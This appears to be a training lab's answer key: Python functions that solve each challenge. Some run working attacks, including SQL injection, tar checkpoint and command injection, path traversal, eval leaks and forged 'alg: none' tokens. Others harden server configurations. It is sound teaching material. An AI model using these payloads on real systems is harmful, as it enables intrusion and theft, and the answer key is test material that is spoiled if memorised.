"""Solutions for every challenge, using only what a player has.

Each function returns text that contains the flags, by objective. Objectives without a
flag are left out: the function brings the lab into the state that they ask for.
"""

import base64
import html
import json
import re
import time
from collections.abc import Callable
from urllib.parse import quote, urlencode

from client import Lab

Solution = Callable[[Lab], dict[str, str]]


def welcome(lab: Lab) -> dict[str, str]:
    _, headers, page = lab.request("/")
    hidden = lab.request("/robots.txt")[2].split("Disallow: ")[1].strip()
    return {
        "page-source": page,
        "response-header": headers["x-welcome"],
        "hidden-page": lab.request(hidden)[2],
    }


def linux_filesystem(lab: Lab) -> dict[str, str]:
    flags = {
        "hidden-file": lab.run("cat $(find /srv/reports -name '.*' -type f)"),
        "file-owner": lab.run("cat $(find /srv/shared -user marta)"),
        "locked-file": lab.run("chmod u+r letters/locked.txt && cat letters/locked.txt"),
        "closed-directory": lab.run(
            "cat $(grep -o '/srv/vault/[a-z0-9.-]*txt' /srv/reports/*.txt)"
        ),
    }
    lab.run("chmod 600 letters/locked.txt")  # The bonus objective.
    return flags


def http_basics(lab: Lab) -> dict[str, str]:
    status, headers, _ = lab.request("/news")
    assert status == 302 and headers["location"] == "/news/latest.html"
    status, door, _ = lab.request("/door")
    assert status == 405
    assert lab.request("/lounge")[0] == 403
    assert "HACKIN{" not in lab.request("/members", headers={"Cookie": "membership=guest"})[2]
    return {
        "redirect": headers["x-editor-note"],
        "method": lab.request("/door", door["allow"])[2],
        "referer": lab.request("/lounge", headers={"Referer": "http://partner.example/"})[2],
        "cookie": lab.request("/members", headers={"Cookie": "membership=gold"})[2],
    }


def sql_injection(lab: Lab) -> dict[str, str]:
    def sign_in(name: str) -> str:
        form = {"Content-Type": "application/x-www-form-urlencoded"}
        body = urlencode({"name": name, "password": "x"})
        return lab.request("/login.php", "POST", form, body)[2]

    def search(text: str) -> str:
        return lab.request(f"/?search={quote(text)}")[2]

    assert "Wrong name or password" in sign_in("admin")
    assert "Teapot" in search("tea") and "HACKIN{" not in search("")
    assert "Database error" in search("'")
    tables = search("' UNION SELECT table_name, 1 FROM information_schema.tables -- ")
    assert "staff_notes" in tables
    # The shop's account cannot read files.
    assert "root:" not in search("' UNION SELECT LOAD_FILE('/etc/passwd'), 1 -- ")
    return {
        "login-bypass": sign_in("admin' -- "),
        "hidden-product": search("' OR 1=1 -- "),
        "other-table": search("' UNION SELECT note, 1 FROM staff_notes -- "),
    }


def python_debug_pages(lab: Lab) -> dict[str, str]:
    _, _, failed = lab.request("/departures/abc")
    form = {"Content-Type": "application/x-www-form-urlencoded"}
    booking = {"name": "Robin", "departure_id": "1", "seats": "two"}
    _, _, failed_booking = lab.request("/bookings", "POST", form, urlencode(booking))
    token = re.search(r"EXPORT_TOKEN</th><td><code>([0-9a-f]+)", failed)
    payment = re.search(r"payment_key</th><td><code>'([^']+)'", html.unescape(failed_booking))
    assert token and payment, "the debug pages lack the token or the payment key"
    return {
        "release-tag": failed.split("release ")[-1],
        "payment-key": payment.group(1),
        "staff-note": lab.request(f"/staff/export?token={token.group(1)}")[2],
    }


def python_search_injection(lab: Lab) -> dict[str, str]:
    def search(term: str) -> str:
        return lab.request("/search?" + urlencode({"route": term}))[2]

    notes = search("zz%' UNION SELECT 9, author, note, 0 FROM staff_notes -- ")
    tables = search(
        "zz%' UNION SELECT 9, table_name, table_schema, 0 FROM information_schema.tables"
        " WHERE table_schema = 'ferry' -- "
    )
    names = re.findall(r"9 \| (\w+) \| ferry", tables)
    # Two tables are unlisted: dock_keys and gate_codes, in alphabetical order.
    [dock_table, gate_table] = sorted(name for name in names if name not in ("departures", "staff_notes"))
    return {
        "staff-note": notes,
        "gate-codes": search(f"zz%' UNION SELECT 9, code, id, 0 FROM {gate_table} -- "),
        "dock-key": search(f"zz%' UNION SELECT 9, key_value, key_name, 0 FROM {dock_table} -- "),
    }


def linux_wildcard_injection(lab: Lab) -> dict[str, str]:
    docs = lab.run("curl -s http://share:8080/")
    script = "cat /srv/private/note > /srv/out/note.txt; cat /srv/private/key > /srv/out/key.txt"
    lab.run(f"printf '%s\\n' '{script}' | curl -s -X PUT --data-binary @- http://share:8080/files/share.sh")
    lab.run("curl -s -X PUT --data-binary '' 'http://share:8080/files/--checkpoint=1'")
    lab.run("curl -s -X PUT --data-binary '' 'http://share:8080/files/--checkpoint-action=exec=sh%20share.sh'")
    lab.run("curl -s http://share:8080/archive")
    return {
        "service-docs": docs,
        "private-note": lab.run("curl -s http://share:8080/out/note.txt"),
        "private-key": lab.run("curl -s http://share:8080/out/key.txt"),
    }


def linux_argument_injection(lab: Lab) -> dict[str, str]:
    docs = lab.run("curl -s http://backup:8080/")
    for name, secret in (("note", "note"), ("key", "key")):
        names = [
            ("name", "--checkpoint=1"),
            ("name", f"--checkpoint-action=exec=cat /srv/private/{secret} > /srv/out/{name}.txt"),
        ]
        lab.run(f"curl -s -X POST 'http://backup:8080/backup?{urlencode(names)}'")
    return {
        "service-docs": docs,
        "private-note": lab.run("curl -s http://backup:8080/out/note.txt"),
        "private-key": lab.run("curl -s http://backup:8080/out/key.txt"),
    }


def linux_archive_symlink(lab: Lab) -> dict[str, str]:
    docs = lab.run("curl -s http://store:8080/")

    def upload(secret: str) -> str:
        pack = (
            f"cd $HOME && ln -sf /srv/private/{secret} {secret}.txt && tar -cf {secret}.tar {secret}.txt"
            f" && curl -s --data-binary @{secret}.tar http://store:8080/import"
        )
        number = re.search(r"\d+", lab.run(pack)).group()  # type: ignore[union-attr]
        return lab.run(f"curl -s http://store:8080/item/{number}/{secret}.txt")

    return {"service-docs": docs, "private-note": upload("note"), "private-key": upload("key")}


def linux_path_filter(lab: Lab) -> dict[str, str]:
    return {
        "service-docs": lab.run("curl -s http://notes:8080/"),
        "private-note": lab.run("curl -s 'http://notes:8080/note?name=....//....//srv/private/note'"),
        "private-key": lab.run("curl -s 'http://notes:8080/note?name=....//....//srv/private/key'"),
    }


def linux_search_path(lab: Lab) -> dict[str, str]:
    docs = lab.run("curl -s http://jobs:8080/")

    def run_report(secret: str) -> str:
        line = f"print(open('/srv/private/{secret}').read())"
        lab.run(f"printf '%s\\n' \"{line}\" > $HOME/report.py")
        lab.run("curl -s -X PUT --data-binary @$HOME/report.py http://jobs:8080/files/report.py")
        number = re.search(r"\d+", lab.run("curl -s -X POST 'http://jobs:8080/jobs?module=report&cwd=/srv/share'")).group()  # type: ignore[union-attr]
        return lab.run(f"curl -s -X POST http://jobs:8080/run/{number}")

    return {"service-docs": docs, "private-note": run_report("note"), "private-key": run_report("key")}


def linux_quoting(lab: Lab) -> dict[str, str]:
    docs = lab.run("curl -s http://listing:8080/")

    def listing(secret: str) -> str:
        return lab.run(
            f"curl -s -G http://listing:8080/list --data-urlencode 'dir=$(cat /srv/private/{secret})'"
        )

    return {"service-docs": docs, "private-note": listing("note"), "private-key": listing("key")}


def linux_sourced_config(lab: Lab) -> dict[str, str]:
    docs = lab.run("curl -s http://updater:8080/")

    def check(secret: str) -> str:
        setting = f"CHANNEL=$(cat /srv/private/{secret})"
        lab.run(f"printf '%s\\n' '{setting}' | curl -s -X PUT --data-binary @- http://updater:8080/settings")
        return lab.run("curl -s -X POST http://updater:8080/check")

    return {"service-docs": docs, "private-note": check("note"), "private-key": check("key")}


def linux_log_forging(lab: Lab) -> dict[str, str]:
    docs = lab.run("curl -s http://audit:8080/")
    lab.run("curl -s -X POST 'http://audit:8080/login?user=x%0AADMIN-OK%20ops'")
    return {
        "service-docs": docs,
        "private-note": lab.run("curl -s 'http://audit:8080/review?file=note'"),
        "private-key": lab.run("curl -s 'http://audit:8080/review?file=key'"),
    }


def linux_directory_search(lab: Lab) -> dict[str, str]:
    welcome = lab.run("cat ~/welcome.txt")
    code = re.search(r"Handover code: ([0-9a-f]{12})", lab.run("cat ~/shift.log")).group(1)  # type: ignore[union-attr]
    handover = lab.run(f"cat /srv/archive/handover-{code}.txt")
    keys = re.search(r"(keys-[0-9a-f]{8}\.txt)", handover).group(1)  # type: ignore[union-attr]
    return {"welcome": welcome, "handover": handover, "keys": lab.run(f"cat /srv/archive/{keys}")}


def linux_group_membership(lab: Lab) -> dict[str, str]:
    return {
        "welcome": lab.run("cat ~/welcome.txt"),
        "handover": lab.run("cat /srv/ops/rotation.txt"),
        "keys": lab.run("cat /srv/ops/vault/key.txt"),
    }


def python_input(lab: Lab) -> dict[str, str]:
    def ask(path: str, value: str) -> str:
        return html.unescape(lab.request(f"{path}={quote(value)}")[2])

    assert "/app/private/backup.txt" in ask("/notes?name", "todo.txt")
    assert "HACKIN{" not in ask("/notes?name", "../private/backup.txt")
    # The other flags must not be readable with the notes reader.
    assert "only .txt" in ask("/notes?name", "....//settings.json")
    assert "42" in ask("/calculator?expression", "6 * 7")
    leak = "{user.__init__.__globals__[SETTINGS][SIGNING_KEY]}"
    return {
        "path-traversal": ask("/notes?name", "....//private/backup.txt"),
        "format-string": ask("/greeting?template", leak),
        "code-execution": ask("/calculator?expression", "open('/app/vault/flag').read()"),
    }


def node_api(lab: Lab) -> dict[str, str]:
    def call(method: str, path: str, token: str = "", body: object = None) -> tuple[int, str]:
        headers = {"Authorization": f"Bearer {token}", "Content-Type": "application/json"}
        data = json.dumps(body) if body is not None else None
        status, _, text = lab.request(f"/api{path}", method, headers, data)
        return status, text

    def encode(value: object) -> str:
        return base64.urlsafe_b64encode(json.dumps(value).encode()).decode().rstrip("=")

    login = call("POST", "/login", body={"name": "player", "password": "parcel-party"})[1]
    token = json.loads(login)["token"]
    header, _, signature = token.split(".")
    assert call("GET", "/me")[0] == 401
    assert call("GET", "/me", f"{header}.{encode({'sub': 7})}.{signature}")[0] == 401
    assert call("GET", "/admin/report", token)[0] == 403
    [own_order] = json.loads(call("GET", "/orders", token)[1])

    call("PATCH", "/me", token, {"role": "admin"})
    forged = f"{encode({'alg': 'none'})}.{encode({'sub': own_order['handledBy']})}."
    return {
        "object-access": call("GET", f"/orders/{own_order['id'] - 2}", token)[1],
        "mass-assignment": call("GET", "/admin/report", token)[1],
        "forged-token": call("GET", "/inbox", forged)[1],
    }


def is_met(lab: Lab, objective: str) -> bool:
    """Run a lab's own check directly, which does not count as an attempt."""
    return "status=0" in lab.run(f"check {objective}; echo status=$?")


def linux_permissions(lab: Lab) -> dict[str, str]:
    # Locking everything is not a solution.
    lab.run("chmod -R 700 server")
    assert not is_met(lab, "public-files")
    lab.run("chmod 000 server/keys/web.key")
    assert not is_met(lab, "private-keys")

    lab.run("chmod 755 server; chmod -R o-w server; chmod 700 server/keys server/scripts/backup.sh")
    lab.run("chmod 600 server/keys/*; find server/public -type f -exec chmod 644 {} +")
    lab.run("find server/public -type d -exec chmod 755 {} +")
    return {}


def nginx_private_files(lab: Lab) -> dict[str, str]:
    lab.run("cp nginx.conf saved; sed -i 's/autoindex on;/deny all;/' nginx.conf; apply")
    assert not is_met(lab, "hidden-files"), "the shop has to keep working"
    assert "Applied" not in lab.run("echo broken >> nginx.conf; apply")

    rules = r"location ~ /\. { deny all; } location ~ \.(bak|sql)$ { deny all; }"
    lab.run(f"cp saved nginx.conf; echo '{rules}' > rules")
    lab.run("sed -i -e 's/autoindex on;/autoindex off; server_tokens off;/' nginx.conf")
    lab.run("sed -i '/autoindex off/r rules' nginx.conf")
    apply(lab)
    return {}


def apache_tidy_server(lab: Lab) -> dict[str, str]:
    lab.run("cp httpd.conf saved; sed -i 's/all granted/all denied/' httpd.conf; apply")
    assert not is_met(lab, "server-status"), "the website has to keep working"

    lab.run("cp saved httpd.conf; sed -i 's/Options Indexes/Options/' httpd.conf")
    lab.run("sed -i 's/Tokens Full/Tokens Prod/; s/Signature On/Signature Off/' httpd.conf")
    lab.run("sed -i 's/TraceEnable On/TraceEnable Off/' httpd.conf")
    lab.run("sed -i '/SetHandler/,/Location/s/granted/denied/' httpd.conf")
    apply(lab)
    return {}


def php_production_settings(lab: Lab) -> dict[str, str]:
    lab.run("sed -i 's/display_errors = On/display_errors = Off/' php.ini; apply")
    assert is_met(lab, "hide-errors") and not is_met(lab, "log-errors")

    lab.run(
        "sed -i 's/log_errors = Off/log_errors = On/; s/expose_php = On/expose_php = Off/' php.ini"
    )
    lab.run("sed -i 's|^;error_log =|error_log = /home/player/logs/php.log|' php.ini")
    lab.run("sed -i 's/httponly = 0/httponly = 1/; s/samesite =/samesite = Lax/' php.ini")
    apply(lab)
    return {}


def postgresql_roles(lab: Lab) -> dict[str, str]:
    def sql(statement: str, role: str = "postgres") -> str:
        return lab.run(f'psql -U {role} -c "{statement}"')

    sql("ALTER ROLE website NOSUPERUSER NOCREATEDB NOCREATEROLE")
    for role in ("website", "reports"):
        sql(f"REVOKE ALL ON ALL TABLES IN SCHEMA public FROM {role}")
    assert not is_met(lab, "website-rights"), "the website still needs some rights"
    assert not is_met(lab, "reports-read-only")

    sql("GRANT SELECT ON products TO website")
    sql("GRANT SELECT, INSERT ON orders TO website")
    sql("GRANT SELECT ON ALL TABLES IN SCHEMA public TO reports")
    sql("ALTER ROLE intern NOLOGIN")
    # The rights have the effect that the checks conclude from the catalog.
    order = "INSERT INTO orders (product_id, quantity) VALUES (1, 1)"
    assert "INSERT 0 1" in sql(order, "website")
    assert "permission denied" in sql("SELECT * FROM customers", "website")
    assert "permission denied" in sql(order, "reports")
    assert "not permitted to log in" in sql("SELECT 1", "intern")
    return {}


def nodejs_input_validation(lab: Lab) -> dict[str, str]:
    original = lab.run("cat app/validate.mjs")
    assert "return null;" in original

    def validate_with(body: str) -> None:
        code = (
            'import { products } from "./products.mjs";\n'
            f"export function validateOrder({{ product, quantity, address }}) {{\n{body}\n}}\n"
        )
        # Encoded, so that the shell leaves the code alone.
        lab.run(f"echo {base64.b64encode(code.encode()).decode()} | base64 -d > app/validate.mjs")

    def try_order(product: str) -> str:
        order = json.dumps({"product": product, "quantity": 1, "address": "x"})
        time.sleep(1.5)  # The running service restarts after a change.
        return lab.run(f"try-order '{order}'")

    validate_with('return "no";')
    assert "400" in try_order("teapot")
    assert not is_met(lab, "product"), "valid orders have to be accepted"
    # A plain lookup also finds inherited properties.
    validate_with('return products[product] ? null : "no";')
    assert "201" in try_order("teapot") and "400" in try_order("sofa")
    assert not is_met(lab, "product")

    validate_with("""
      if (!Number.isInteger(quantity) || quantity < 1 || quantity > 100) return "no";
      if (typeof product !== "string" || !Object.hasOwn(products, product)) return "no";
      if (typeof address !== "string" || !address.trim() || address.length > 200) return "no";
      return null;
    """)
    lab.run("sed -i 's/, details: error.stack//' app/server.mjs")
    return {}


def apply(lab: Lab) -> None:
    """Apply a changed configuration, and check that it outlives the terminal."""
    assert "Applied" in lab.run("apply")
    time.sleep(2)  # By then, everything that the terminal started has been ended.


def write_file(lab: Lab, path: str, text: str) -> None:
    """Replace a file. Encoded, so that the shell leaves the content alone."""
    data = base64.b64encode(text.encode()).decode()
    for start in range(0, len(data), 1500):
        redirect = ">" if start == 0 else ">>"
        lab.run(f"echo {data[start : start + 1500]} {redirect} /tmp/upload")
    lab.run(f"base64 -d /tmp/upload > {path}")


def linux_account_audit(lab: Lab) -> dict[str, str]:
    # Removing accounts and jobs altogether is not a solution.
    lab.run("cp -r audit saved; sed -i /support/d audit/etc/passwd; rm audit/etc/cron.d/*")
    assert not is_met(lab, "second-root") and not is_met(lab, "scheduled-jobs")
    lab.run("rm -r audit; mv saved audit; cd audit/etc; sed -i '/tmp/d; /report/d' cron.d/*")
    lab.run("cd audit/etc; sed -i 's/^support:x:0:/support:x:1003:/' passwd")
    nologin = "s#^(postgres|legacy)(:.*):[^:]*$#\\1\\2:/usr/sbin/nologin#"
    lab.run(f"cd audit/etc; sed -Ei '{nologin}' passwd; sed -i 's/^guest::/guest:!:/' shadow")
    # A rule without the arguments would allow every use of systemctl.
    lab.run("cd audit/etc; sed -i '/^ben /d; /^deploy/s#ALL$#/usr/bin/systemctl#' sudoers")
    assert not is_met(lab, "sudo-rules")
    lab.run("cd audit/etc; sed -i '/^deploy/s#$# restart shop#' sudoers")
    return {}


def nginx_headers_and_limits(lab: Lab) -> dict[str, str]:
    config = lab.run("cat nginx.conf")
    config = config[config.index("worker_processes") : config.rindex("}") + 1].replace("\r", "")

    def use(headers: str, zone_key: str, repeat_headers: bool) -> None:
        text = config.replace(
            "http {", f"http {{ limit_req_zone {zone_key} zone=a:1m rate=10r/m;", 1
        )
        login = (
            f"{headers} location = /login {{ limit_req zone=a burst=5 nodelay;"
            " limit_req_status 429; proxy_pass http://127.0.0.1:8081; }"
        )
        text = text.replace("client_max_body_size 0;", f"client_max_body_size 1m; {login}")
        if repeat_headers:
            text = text.replace("root /srv/site;", f"root /srv/site; {headers}")
        write_file(lab, "nginx.conf", text)
        apply(lab)

    names = ("X-Content-Type-Options nosniff", "X-Frame-Options DENY")
    policy = "Content-Security-Policy \"default-src 'self'\""
    simple = " ".join(f"add_header {header};" for header in (*names, policy))
    complete = simple.replace(";", " always;")
    # Headers that are missing from error pages, and one limit for all clients together.
    use(simple, "$server_port", repeat_headers=True)
    assert is_met(lab, "security-headers") and not is_met(lab, "headers-everywhere")
    lab.run("curl -s -o /dev/null 'http://127.0.0.1:8080/login?[1-30]'")
    assert not is_met(lab, "login-limit")
    # Headers that the location for static files does not inherit.
    use(complete, "$binary_remote_addr", repeat_headers=False)
    assert not is_met(lab, "headers-everywhere")

    use(complete, "$binary_remote_addr", repeat_headers=True)
    assert is_met(lab, "login-limit") and is_met(lab, "login-limit"), "the check can be repeated"
    return {}


def apache_access_rules(lab: Lab) -> dict[str, str]:
    lab.run("cp httpd.conf saved")

    def use(manager: str, method: str) -> None:
        rules = f"""
            <Location "/admin/">
                AuthType Basic
                AuthName "Manager"
                AuthUserFile /srv/auth/users
                Require {manager}
            </Location>
            <Location "/reports/">
                Require ip 127.0.5.0/24
            </Location>
            <Location "/api/">
                Require {method}
            </Location>
        """
        write_file(lab, "rules", rules)
        lab.run("cat saved rules > httpd.conf")
        lab.run("sed -i 's/AllowOverride All/AllowOverride None/' httpd.conf")
        apply(lab)

    use("valid-user", "all denied")
    assert not is_met(lab, "manager-area"), "the account visitor must stay outside"
    assert not is_met(lab, "read-only-interface"), "reading has to keep working"
    use("user manager", "method GET")
    return {}


def php_prepared_statements(lab: Lab) -> dict[str, str]:
    def page(name: str, body: str) -> None:
        write_file(lab, f"app/{name}.php", f'<?php\nrequire "db.php";\n{body}\n')

    # Removing apostrophes damages honest input.
    lab.run('sed -i \'s/?? "";/?? ""; $text = str_replace(chr(39), "", $text);/\' app/search.php')
    assert not is_met(lab, "search")
    # The name of a column cannot be a placeholder: this sorts by a constant.
    listing = """
        $sort = $_GET["sort"] ?? "title";
        %s
        echo "<h1>All books</h1>\\n<ul>\\n";
        foreach ($statement as $book) {
            echo "<li>" . htmlspecialchars($book["title"]) . ": " . $book["price"] . "</li>\\n";
        }
        echo "</ul>\\n";
    """
    query = "SELECT title, price FROM books ORDER BY"
    page("list", listing % f'$statement = $db->prepare("{query} ?"); $statement->execute([$sort]);')
    assert not is_met(lab, "sorting")

    allowed = 'if (!in_array($sort, ["title", "author", "price"], true)) $sort = "title";'
    page("list", listing % f'{allowed} $statement = $db->query("{query} $sort");')
    page(
        "search",
        """
        $statement = $db->prepare("SELECT title FROM books WHERE title LIKE ? ORDER BY title");
        $statement->execute(["%" . ($_GET["text"] ?? "") . "%"]);
        echo "<h1>Search</h1>\\n<ul>\\n";
        foreach ($statement as $book) {
            echo "<li>" . htmlspecialchars($book["title"]) . "</li>\\n";
        }
        echo "</ul>\\n";
        """,
    )
    page(
        "login",
        """
        $sql = "SELECT name FROM customers WHERE name = ? AND password = ?";
        $statement = $db->prepare($sql);
        $statement->execute([$_POST["name"] ?? "", $_POST["password"] ?? ""]);
        $customer = $statement->fetch();
        echo $customer ? "Welcome, " . htmlspecialchars($customer["name"]) : "Wrong name or password";
        """,
    )
    page(
        "book",
        """
        $statement = $db->prepare("SELECT title, author, price FROM books WHERE id = ?");
        $statement->execute([$_GET["id"] ?? ""]);
        $book = $statement->fetch();
        if (!$book) { http_response_code(404); exit("Not found"); }
        echo "<h1>" . htmlspecialchars($book["title"]) . "</h1>";
        """,
    )
    return {}


def postgresql_connection_rules(lab: Lab) -> dict[str, str]:
    # New rules at the end have no effect, because the first match counts.
    lab.run("echo 'host all postgres 127.0.0.1/32 reject' >> pg_hba.conf; apply")
    assert not is_met(lab, "local-administrator")
    assert "Not applied" in lab.run("cp pg_hba.conf saved; echo nonsense >> pg_hba.conf; apply")
    lab.run("cp saved pg_hba.conf; apply")

    # Without the setting, the server would store MD5 again.
    lab.run("""psql -U postgres -c "ALTER ROLE website PASSWORD 'silver-spoon'" """)
    assert not is_met(lab, "modern-passwords")
    for role, password in (("website", "silver-spoon"), ("reports", "paper-crane")):
        change = f"ALTER ROLE {role} PASSWORD '{password}'"
        lab.run(
            f"""psql -U postgres -c "SET password_encryption = 'scram-sha-256'" -c "{change}" """
        )

    rules = "local all postgres trust\nlocal {0} website,reports scram-sha-256\n"
    rules += "host {0} website,reports 127.0.0.1/32 scram-sha-256\n"
    write_file(lab, "pg_hba.conf", rules.format("all"))
    apply(lab)
    assert is_met(lab, "passwords-required") and not is_met(lab, "one-database")
    write_file(lab, "pg_hba.conf", rules.format("shop"))
    apply(lab)
    return {}


def nodejs_authorization(lab: Lab) -> dict[str, str]:
    routes = lab.run("cat app/routes.mjs").replace("\r", "")
    routes = routes[routes.index("import {") : routes.rindex("}") + 1] + "\n"
    found = 'if (!document) sendError(404, "Not found");'
    may_read = "(document.owner === user.id || document.sharedWith.includes(user.id))"
    read = f'if (!document || !{may_read}) sendError(404, "Not found");'

    # Whoever may read must not be able to write for that reason.
    write_file(lab, "app/routes.mjs", routes.replace(found, read))
    assert is_met(lab, "read-access") and not is_met(lab, "write-access")

    before, after = routes.split("export function changeDocument")
    owner = f'{read} if (document.owner !== user.id) sendError(403, "Owner only");'
    routes = (
        before.replace(found, read) + "export function changeDocument" + after.replace(found, owner)
    )
    routes = routes.replace(
        "return Object.assign(user, changes);",
        'if (typeof changes.displayName === "string") user.displayName = changes.displayName;'
        " return user;",
    )
    routes = routes.replace(
        "return Object.values(users);",
        'if (user.role !== "admin") sendError(403, "Administrators only");'
        " return Object.values(users);",
    )
    write_file(lab, "app/routes.mjs", routes)
    time.sleep(1.5)  # The running service restarts after a change.
    assert "404" in lab.run("ask cleo GET /documents/1")
    return {}


def read_file(lab: Lab, path: str) -> str:
    """Return a file exactly, without what a terminal does to its output."""
    output = lab.run(f"base64 -w0 {path}; echo")
    return base64.b64decode(max(re.findall(r"[A-Za-z0-9+/=]+", output), key=len)).decode()


def replace(text: str, *changes: tuple[str, str]) -> str:
    """Replace each text once, and make sure that it is there."""
    for old, new in changes:
        assert old in text, f"{old!r} is missing"
        text = text.replace(old, new, 1)
    return text


def linux_incident_response(lab: Lab) -> dict[str, str]:
    # The address with the most attempts never got in.
    report = "account: backup\naddress: {}\ntime: 02:41\n"
    write_file(lab, "report.txt", report.format("203.0.113.44"))
    assert not is_met(lab, "first-entry")
    write_file(lab, "report.txt", report.format("198.51.100.23"))

    # The comment of the foreign key names Ben, whose own key has another one.
    lab.run("cd server/root/.ssh; cp authorized_keys /tmp/keys; sed -i /ben@laptop/d *_keys")
    assert not is_met(lab, "foreign-keys")
    lab.run("cp /tmp/keys server/root/.ssh/authorized_keys")
    lab.run("sed -i /ben@office/d server/root/.ssh/authorized_keys")

    # The date of the third place was forged.
    lab.run("cd server/etc; rm systemd/system/shop-metrics.service profile.d/locale-fix.sh")
    assert not is_met(lab, "autostart")
    lab.run("rm server/etc/ld.so.preload")

    # The checksums on the server itself match the changed program.
    lab.run("rm server/usr/local/bin/.font-cache")
    matches = "sha256sum -c --quiet {} && echo all fi''ne"
    checksums = matches.format("../../../var/lib/shop/checksums")
    assert "all fine" in lab.run(f"cd server/usr/local/bin; {checksums}")
    assert not is_met(lab, "programs")
    lab.run("cp trusted/originals/shop-report server/usr/local/bin/")

    lab.run("rm server/etc/ssh/sshd_config.d/50-cloud-init.conf")
    assert "passwordauthentication no" in lab.run("show-ssh-settings anna 192.0.2.10")
    assert not is_met(lab, "ssh-settings"), "other users and addresses have other settings"
    lab.run("cd server/etc/ssh; rm sshd_config.d/60-office.conf; sed -i '/^Match/,$d' sshd_config")
    return {}


def nginx_trust_boundaries(lab: Lab) -> dict[str, str]:
    config = read_file(lab, "nginx.conf")
    shop = read_file(lab, "shop.conf")
    caching = "proxy_cache_valid 200 1m;"

    # Each of the two directives alone still mixes up the pages of different visitors.
    for directive in ("proxy_cache_bypass", "proxy_no_cache"):
        half = replace(shop, (caching, f"{caching} {directive} $cookie_session;"))
        write_file(lab, "shop.conf", half)
        apply(lab)
        assert not is_met(lab, "shared-cache")

    header = 'add_header Strict-Transport-Security "max-age=31536000" always;'
    both = "proxy_cache_bypass $cookie_session; proxy_no_cache $cookie_session;"
    shop = replace(
        shop,
        (caching, f"{caching} {both}"),
        ("location /static {", "location /static/ {"),
    )
    config = replace(
        config,
        ("0.0.0.0/0", "127.0.7.1"),
        ("TLSv1 TLSv1.1 ", ""),
        ("ALL:@SECLEVEL=0", "HIGH:!aNULL"),
        ("include shop.conf;", "return 301 https://shop.example$request_uri;"),
        ("include shop.conf;", f"{header} include shop.conf;"),
    )
    # The first location has a header of its own, and so does not inherit the other one.
    write_file(lab, "shop.conf", shop)
    write_file(lab, "nginx.conf", config)
    apply(lab)
    assert not is_met(lab, "encryption") and not is_met(lab, "unknown-names")

    write_file(lab, "shop.conf", replace(shop, ("add_header", f"{header} add_header")))
    refuse = (
        "server { listen 127.0.0.1:8080 default_server;"
        " listen 127.0.0.1:8443 ssl default_server; return 444; }\n"
    )
    write_file(lab, "nginx.conf", replace(config, ("    server {", f"{refuse}    server {{")))
    apply(lab)
    return {}


def apache_side_doors(lab: Lab) -> dict[str, str]:
    config = read_file(lab, "httpd.conf")

    def directory(name: str, *lines: str) -> str:
        return "\n".join((f'<Directory "/srv/site/{name}">', *lines, "</Directory>\n"))

    login = ("AuthType Basic", "AuthName Internal", "AuthUserFile /srv/auth/users")
    internal = directory("internal", *login, "Require user manager")
    name = "%{SSL_CLIENT_S_DN_CN} == 'city-library'"
    verified = "%{SSL_CLIENT_VERIFY} == 'SUCCESS'"

    def use(text: str, verify: str, uploads: str, partners: str) -> None:
        certificates = f"SSLCACertificateFile /srv/tls/partners-ca.crt\nSSLVerifyClient {verify}\n"
        text = replace(text, ("SSLEngine on\n", f"SSLEngine on\n{certificates}"))
        text += internal + directory("uploads", "Options None", uploads)
        write_file(lab, "httpd.conf", text + directory("partners", f'Require expr "{partners}"'))
        apply(lab)

    # Each of these looks right: refusing uploads, protecting the files but keeping the
    # section for old links, and reading a name from a certificate that nobody verified.
    use(config, "optional_no_ca", "", name)
    for objective in ("uploads", "side-doors", "partner-certificates"):
        assert not is_met(lab, objective), objective
    # The former partner has a valid certificate, too.
    use(config, "optional", "", verified)
    assert not is_met(lab, "partner-certificates")
    # Refusing every proxy request also stops the stock list.
    denied = '<Proxy "*">\n    Require all denied'
    write_file(lab, "httpd.conf", replace(config, ('<Proxy "*">\n    Require all granted', denied)))
    apply(lab)
    assert not is_met(lab, "open-proxy")

    conditions = "    Require ip 127.0.5.0/24\n    Require user manager\n"
    config = replace(
        config,
        ("ProxyRequests On", "ProxyRequests Off"),
        ('<Location "/old/">\n    Require all granted\n</Location>\n', ""),
        (conditions, f"<RequireAll>\n{conditions}</RequireAll>\n"),
    )
    use(config, "optional", "SetHandler default-handler", f"{verified} && {name}")
    return {}


def php_members_area(lab: Lab) -> dict[str, str]:
    def change(page: str, *changes: tuple[str, str]) -> None:
        path = f"app/{page}.php"
        write_file(lab, path, replace(read_file(lab, path), *changes))

    modern = "password_hash($password, PASSWORD_DEFAULT)"
    change("register", ("md5($password)", modern))
    # Accepting the old format is not enough. It also has to be replaced.
    change(
        "login",
        (
            '!$member || $member["password"] !== md5($password)',
            '!$member || !(($old = hash_equals($member["password"], md5($password)))'
            ' || password_verify($password, $member["password"]))',
        ),
    )
    assert not is_met(lab, "password-storage")
    update = "UPDATE members SET password = ? WHERE name = ?"
    change(
        "login",
        (
            "$_SESSION",
            f'if ($old) $db->prepare("{update}")->execute([{modern}, $name]);\n$_SESSION',
        ),
    )

    change("login", ("$_SESSION", "session_regenerate_id(true);\n$_SESSION"))
    assert not is_met(lab, "session-numbers"), "signing out has to end the session"
    change("logout", ("setcookie", "session_destroy();\nsetcookie"))

    # A token that is not bound to the session protects nobody.
    form = (
        '<form method="post">',
        '<form method="post"><input name="token" value="<?= $token ?>">',
    )
    compare = 'if (!hash_equals($token, (string) ($_POST["token"] ?? ""))) stop(403, "Again");'
    member = "$member = signed_in_member($db);"
    original = read_file(lab, "app/email.php")
    change(
        "email",
        form,
        ("    $email =", f"    {compare}\n    $email ="),
        (member, f'{member}\n$token = md5("the same for everybody");'),
    )
    assert not is_met(lab, "forged-requests")
    write_file(lab, "app/email.php", original)
    change(
        "email",
        form,
        ("    $email =", f"    {compare}\n    $email ="),
        (member, f'{member}\n$token = $_SESSION["token"] ??= bin2hex(random_bytes(16));'),
    )

    # A real picture can contain a program, so its name matters as well.
    content = '(new finfo(FILEINFO_MIME_TYPE))->file($picture["tmp_name"])'
    change("upload", ('$picture["type"]', content))
    assert not is_met(lab, "uploads")
    change("upload", ('$file = $picture["name"]', '$file = bin2hex(random_bytes(16)) . ".png"'))

    # Comparing the result comes too late: the object exists by then.
    design = '$design = $choice["design"] ?? "light";'
    change("design", (design, f'{design}\nif ($design !== "dark") $design = "light";'))
    assert not is_met(lab, "cookie-content")
    change(
        "design",
        ("base64_encode(serialize($choice))", "json_encode($choice)"),
        (
            'unserialize(base64_decode($_COOKIE["choice"] ?? ""))',
            'json_decode($_COOKIE["choice"] ?? "", true)',
        ),
    )
